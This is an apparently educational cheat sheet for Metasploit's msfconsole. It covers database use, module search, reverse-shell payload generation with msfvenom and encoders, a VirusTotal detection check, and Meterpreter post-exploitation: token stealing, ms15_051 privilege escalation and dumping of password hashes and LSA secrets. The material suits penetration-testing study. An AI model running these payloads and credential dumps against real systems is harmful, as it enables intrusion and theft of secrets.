---
title: 'Metasploit (MSFConsole)'
description: 'Databases, module search, sessions, payloads/encoders, and Meterpreter post-exploitation'
category: 'Tools'
pubDate: '2026-12-29'
---

## Databases

`msfconsole` uses a Postgres-backed database to keep track of scan results, hosts, services, and credentials.

### Setting Up the Database

```shell-session
sudo service postgresql status
sudo systemctl start postgresql
sudo msfdb init
sudo msfdb run
```

```shell-session
msf6 > help database

db_connect        Connect to an existing database
db_disconnect     Disconnect from the current database instance
db_export         Export a file containing the contents of the database
db_import         Import a scan result file (filetype will be auto-detected)
db_nmap           Executes nmap and records the output automatically
db_rebuild_cache  Rebuilds the database-stored module cache
db_status         Show the current database status
hosts             List all hosts in the database
loot              List all loot in the database
notes             List all notes in the database
services          List all services in the database
vulns             List all vulnerabilities in the database
workspace         Switch between database workspaces
```

### Workspaces

```shell-session
msf6 > workspace
msf6 > workspace -a Target_1
msf6 > workspace Target_1
```

### Importing Scan Results

```shell-session
msf6 > db_import Target.xml
msf6 > hosts
msf6 > services
```

### Using Nmap Inside MSFConsole

```bash
msf6 > db_nmap -sV -sS 10.10.10.8
msf6 > hosts
msf6 > services
```

### Data Backup

```shell-session
msf6 > db_export -f xml backup.xml
```

### Stored Credentials

```shell-session
msf6 > creds -h

# Adding
creds add user:admin password:notpassword realm:workgroup
creds add user:admin ntlm:E2FC15074BF7751DD408E6B105741864:A1074A69B1BDE45403AB680504BBDD1A
creds add user:sshadmin ssh-key:/path/to/id_rsa

# Listing
creds                   # all credentials
creds 1.2.3.4/24        # within a range
creds -p 22-25,445      # nmap port specification
creds -s ssh,smb        # by service
creds -t NTLM           # by type

# Deleting
creds -d -s smb
```

## Searching for Modules

```bash
msfconsole -q

# Basic search
search <keyword>

# Advanced search with filters
search type:exploit platform:windows cve:2021 rank:excellent
search cve:2017 type:exploit platform:-linux  # exclude Linux
```

### Searching for a Specific Payload

```shell-session
msf6 exploit(windows/smb/ms17_010_eternalblue) > grep meterpreter show payloads
msf6 exploit(windows/smb/ms17_010_eternalblue) > grep -c meterpreter show payloads
msf6 exploit(windows/smb/ms17_010_eternalblue) > grep meterpreter grep reverse_tcp show payloads
```

### Selecting a Payload

```shell-session
msf6 exploit(windows/smb/ms17_010_eternalblue) > show options
msf6 exploit(windows/smb/ms17_010_eternalblue) > grep meterpreter grep reverse_tcp show payloads
msf6 exploit(windows/smb/ms17_010_eternalblue) > set payload 15
```

### Search Keywords

- `cve:year` — CVE by year
- `type:type` — module type
- `platform:os` — target OS
- `rank:rank` — reliability rank
- `author:name` — module author
- `port:number` — target port

## Using a Module

```bash
use 0                 # by number
use module_name       # by module name
info                  # module information
```

Exploit module parameters:

| Parameter | Description |
|---|---|
| `RHOSTS` | IP address of the remote (target) host. |
| `RPORT` | Just needs confirming, e.g. 445 for SMB. |

Payload parameters:

| Parameter | Description |
|---|---|
| `LHOST` | Attacker's own IP address. |
| `LPORT` | Just needs confirming the port isn't already in use. |

## Sessions & Jobs

```shell-session
msf6 exploit(windows/smb/psexec_psh) > sessions
msf6 exploit(windows/smb/psexec_psh) > sessions -i 1
```

```shell-session
msf6 exploit(multi/handler) > jobs -h
msf6 exploit(multi/handler) > exploit -j        # run as a background job
msf6 exploit(multi/handler) > jobs -l           # list running jobs
```

## Payloads & Encoders

### Common Payload Types (Windows)

| Payload | Description |
|---|---|
| `generic/custom` | Generic listener, multi-use |
| `generic/shell_bind_tcp` | Generic listener, multi-use, normal shell, TCP bind |
| `generic/shell_reverse_tcp` | Generic listener, multi-use, normal shell, reverse TCP |
| `windows/x64/exec` | Executes an arbitrary command (x64) |
| `windows/x64/loadlibrary` | Loads an arbitrary x64 library path |
| `windows/x64/messagebox` | Spawns a customizable MessageBox dialog |
| `windows/x64/shell_reverse_tcp` | Normal shell, single payload, reverse TCP |
| `windows/x64/shell/reverse_tcp` | Normal shell, stager + stage, reverse TCP |
| `windows/x64/shell/bind_ipv6_tcp` | Normal shell, stager + stage, IPv6 bind TCP |
| `windows/x64/meterpreter/$` | Meterpreter payload + varieties above |
| `windows/x64/powershell/$` | Interactive PowerShell sessions + varieties above |
| `windows/x64/vncinject/$` | VNC server (reflective injection) + varieties above |

### Show Encoders

```bash
show encoders

set payload windows/x64/meterpreter/reverse_tcp
show encoders
```

### Generate a Payload (No Encoder)

```bash
msfvenom -a x86 --platform windows -p windows/shell/reverse_tcp LHOST=127.0.0.1 LPORT=4444 -b "\x00" -f perl
```

### Generate a Payload With an Encoder

```bash
msfvenom -a x86 --platform windows -p windows/shell/reverse_tcp LHOST=127.0.0.1 LPORT=4444 -b "\x00" -f perl -e x86/shikata_ga_nai
```

### Common Encoders

```bash
x86/shikata_ga_nai   # most common
x86/alpha_mixed
x86/nonalpha
x64/xor
x64/xor_dynamic
```

### VirusTotal Check

```bash
msf-virustotal -k APIKEY -f TeamViewerInstall.exe
```

![VirusTotal detection results for a scanned executable — 52 of 65 engines flagged it](/cheatsheets/metasploit-msfconsole/virustotal-detection.png)

## Meterpreter

### Navigation

```shell-session
meterpreter > cd Users
meterpreter > ls
meterpreter > shell

C:\Users>
```

### Migration & Token Stealing

```shell-session
meterpreter > getuid
meterpreter > ps
meterpreter > steal_token 1836
meterpreter > getuid

Server username: NT AUTHORITY\NETWORK SERVICE
```

### Interacting With the Target

```cmd
c:\Inetpub>dir
c:\Inetpub>cd AdminScripts
```

### Backgrounding and Local Exploit Suggestion

```shell-session
meterpreter > bg
msf6 > search local_exploit_suggester
msf6 post(multi/recon/local_exploit_suggester) > set SESSION 1
msf6 post(multi/recon/local_exploit_suggester) > run

[+] 10.10.10.15 - exploit/windows/local/ms15_051_client_copy_image: The target appears to be vulnerable.
```

### Local Privilege Escalation

```shell-session
msf6 exploit(windows/local/ms15_051_client_copy_image) > set session 1
msf6 exploit(windows/local/ms15_051_client_copy_image) > set LHOST tun0
msf6 exploit(windows/local/ms15_051_client_copy_image) > run

meterpreter > getuid

Server username: NT AUTHORITY\SYSTEM
```

### Dumping Hashes & Secrets

```shell-session
meterpreter > hashdump

Administrator:500:c74761604a24f0dfd0a9ba2c30e462cf:d6908f022af0373e9e21b8a241c86dca:::
```

```shell-session
meterpreter > lsa_dump_sam

[+] Running as SYSTEM
[*] Dumping SAM
```

```shell-session
meterpreter > lsa_dump_secrets

[+] Running as SYSTEM
[*] Dumping LSA secrets
```
